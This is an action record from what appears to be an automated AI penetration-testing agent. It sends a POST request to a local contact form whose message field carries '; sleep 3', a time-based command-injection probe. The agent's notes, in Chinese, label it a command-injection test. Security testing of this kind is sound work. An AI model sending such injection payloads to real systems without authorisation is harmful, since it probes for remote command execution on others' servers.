# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 执行命令注入sleep payload测试

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, timeout 10s","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"https\": \"auto\", \"method\": \"POST\", \"post-params\": \"name=test\u0026email=test@test.com\u0026message=; sleep 3\", \"redirect-times\": 0, \"show-request\": \"yes\", \"timeout\": 10, \"url\": \"http://127.0.0.1:32812/contact.php\"}","human_readable_thought":"执行命令注入sleep payload测试","identifier":"contact_cmdi_sleep_test","next_movements":[{"content":"联系表单命令注入测试","id":"contact_cmdi_test","op":"doing"}]}
```

